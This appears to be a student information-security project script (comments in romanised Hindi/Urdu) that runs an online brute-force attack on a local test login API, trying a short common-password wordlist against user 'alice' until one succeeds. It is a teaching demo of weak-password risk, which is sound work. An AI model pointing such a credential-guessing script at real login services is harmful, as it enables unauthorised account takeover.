"""
Part B — Online Brute Force Attack Script
IS Project
 
Usage:
    1. Pehle app.py chalao:   python app.py
    2. Phir yeh chalao:       python brute_force_attack.py
"""
 
import requests
import time
 
# ─────────────────────────────────────────────
#  CONFIG — Yahan apni settings daalo
# ─────────────────────────────────────────────
 
BASE_URL    = "http://127.0.0.1:5000/api/login"
TARGET_USER = "alice"   # Jis user par attack karna hai
 
# Wordlist — jitne passwords try karne hain
# IMPORTANT: Is list mein target ka ACTUAL password hona chahiye
WORDLIST = [
    "wrong1",
    "wrong2",
    "test",
    "123456",
    "password",
    "qwerty",
    "admin",
    "letmein",
    "hello123",   # ← alice actual password
    "sunshine",
    "dragon",
]
 
DELAY = 0.3  # seconds between each attempt
 
# ─────────────────────────────────────────────
#  Attack
# ─────────────────────────────────────────────
 
def run_attack(username, wordlist):
    print(f"\n{'='*55}")
    print(f"  BRUTE FORCE ATTACK")
    print(f"  Target   : {username}")
    print(f"  Passwords: {len(wordlist)}")
    print(f"{'='*55}\n")
 
    for attempt_num, password in enumerate(wordlist, 1):
 
        payload = {"username": username, "password": password}
 
        try:
            resp = requests.post(BASE_URL, json=payload, timeout=5)
        except requests.exceptions.ConnectionError:
            print("❌ Server se connect nahi hua!")
            print("   app.py pehle chalao: python app.py")
            return
 
        data = resp.json()
 
        if data.get("success"):
            print(f"  #{attempt_num:>3}  '{password:<18}' → ✅ PASSWORD MIL GAYA!")
            print(f"\n{'='*55}")
            print(f"  ATTACK SUCCESSFUL!")
            print(f"  Username : {username}")
            print(f"  Password : {password}")
            print(f"  Attempts : {attempt_num}")
            print(f"{'='*55}\n")
            return
 
        else:
            msg = data.get("message", "failed")
            print(f"  #{attempt_num:>3}  '{password:<18}' → ❌ {msg}")
 
        time.sleep(DELAY)
 
    print(f"\n{'='*55}")
    print(f"  Password nahi mila — wordlist khatam")
    print(f"  Tip: Wordlist mein sahi password add karo")
    print(f"{'='*55}\n")
 
 
# ─────────────────────────────────────────────
#  Main
# ─────────────────────────────────────────────
 
if __name__ == "__main__":
    print("\n" + "="*55)
    print("  IS PROJECT — ONLINE BRUTE FORCE ATTACK")
    print("="*55)
    print(f"  URL    : {BASE_URL}")
    print(f"  Target : {TARGET_USER}")
 
    run_attack(TARGET_USER, WORDLIST)
 
    print("Done! Admin panel: http://127.0.0.1:5000/admin/users")